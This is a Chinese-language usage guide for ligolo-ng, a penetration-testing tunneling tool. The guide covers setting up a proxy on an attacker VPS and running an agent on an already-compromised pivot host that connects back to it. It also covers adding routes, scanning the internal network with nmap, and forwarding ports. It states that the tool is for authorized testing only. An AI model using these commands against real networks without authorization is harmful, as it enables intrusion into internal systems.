# ligolo-ng 使用文档

## 1. 工具简介

**ligolo-ng** 是一个轻量级隧道/穿透工具，通过 TUN 接口实现类似 VPN 的效果，无需 SOCKS 代理。

- 官方仓库：https://github.com/nicocha30/ligolo-ng
- 文档：https://docs.ligolo.ng/
- Agent 端无需高权限
- 支持 TCP / UDP / ICMP

---

## 2. 角色说明

| 角色 | 说明 | 运行组件 |
|------|------|----------|
| 攻击机 / VPS | 你控制的有公网 IP 的机器 | `proxy` |
| 跳板机（Pivot） | 已获取权限的目标主机 | `agent` |
| 内网目标 | 跳板机所能访问的其他主机 | — |

---

## 3. 环境准备

### 3.1 下载

从 [Releases](https://github.com/nicocha30/ligolo-ng/releases) 下载对应平台文件：

- `proxy`：运行在 VPS / 攻击机
- `agent`：运行在跳板机

### 3.2 在 VPS 上创建 TUN 接口

```bash
sudo ip tuntap add user $USER mode tun ligolo
sudo ip link set ligolo up
```

验证：

```bash
ip link show ligolo
```

---

## 4. 标准使用流程（推荐：VPS 中转）

### 拓扑

```text
本地电脑 --SSH--> 公网 VPS (proxy) <--反向连接-- 跳板机 (agent) --> 内网
```

### 步骤 1：VPS 上启动 proxy

```bash
chmod +x proxy
./proxy -selfcert -laddr 0.0.0.0:11601
```

### 步骤 2：跳板机上运行 agent

```bash
# Linux
chmod +x agent
./agent -connect <VPS公网IP>:11601 -ignore-cert

# Windows
agent.exe -connect <VPS公网IP>:11601 -ignore-cert
```

### 步骤 3：在 proxy 界面建立隧道

```text
session          # 选择上线的 agent
ifconfig         # 查看跳板机网卡与网段
start            # 启动隧道
```

### 步骤 4：在 VPS 上添加路由

```bash
# 示例：跳板机所在网段为 172.17.0.0/16
sudo ip route add 172.17.0.0/16 dev ligolo
```

验证路由：

```bash
ip route | grep ligolo
```

### 步骤 5：直接访问内网

```bash
# 主机发现
nmap -sn 172.17.0.0/24

# 端口扫描
nmap -sT -p 22,80,443,5432,3306 172.17.0.0/24

# 直接连接服务
curl http://172.17.0.3
psql -h 172.17.0.4 -U postgres
ssh user@172.17.0.5
```

---

## 5. 端口转发（Listener）

在 ligolo 交互界面中，可在跳板机上开启监听并转发：

```text
listener_add --addr 0.0.0.0:8080 --to 10.0.0.5:80
listener_add --addr 0.0.0.0:2222 --to 127.0.0.1:22
```

- `--addr`：跳板机上监听的地址和端口
- `--to`：转发目标

---

## 6. 常见问题

### 6.1 路由添加失败（File exists）

原因：本地已有相同网段（常见于本机也运行了 Docker）。

解决：

```bash
# 查看冲突路由
ip route | grep 172.17

# 临时删除后重新添加
sudo ip route del 172.17.0.0/16
sudo ip route add 172.17.0.0/16 dev ligolo
```

### 6.2 Agent 连不上

- 检查 VPS 防火墙是否放行 11601 端口
- 确认 proxy 使用了 `-laddr 0.0.0.0:11601`
- 云服务器安全组需放行对应端口

### 6.3 隧道建立后无法访问

- 确认已执行 `start`
- 确认路由指向 `ligolo` 接口
- 在 ligolo 界面执行 `ifconfig` 核对真实网段

### 6.4 nmap 扫描异常

建议使用：

```bash
nmap --unprivileged -sT ...
```

---

## 7. 常用命令速查

### Proxy 端（VPS）

```bash
# 启动
./proxy -selfcert -laddr 0.0.0.0:11601

# 创建接口（新版本也可在界面内创建）
sudo ip tuntap add user $USER mode tun ligolo
sudo ip link set ligolo up
```

### ligolo 交互界面

| 命令 | 作用 |
|------|------|
| `session` | 选择 agent |
| `ifconfig` | 查看跳板机网络信息 |
| `start` | 启动隧道 |
| `listener_add` | 添加端口转发 |
| `listener_list` | 查看已有监听 |
| `route_add` | 添加路由（部分版本支持） |

### Agent 端

```bash
./agent -connect <IP>:11601 -ignore-cert
./agent -connect <IP>:11601 -ignore-cert -retry   # 断线重连
```

---

## 8. 注意事项

1. 仅限授权测试环境使用。
2. Agent 端无需 root，Proxy 端需要能创建 TUN 接口。
3. 使用 `-ignore-cert` 仅适用于测试环境。
4. 使用完毕后记得清理路由与接口，避免影响正常网络。
5. 若本机与跳板机网段冲突，优先在 VPS 上操作。

---

## 9. 清理

```bash
# 删除路由
sudo ip route del 172.17.0.0/16

# 关闭接口
sudo ip link set ligolo down
sudo ip link delete ligolo
```
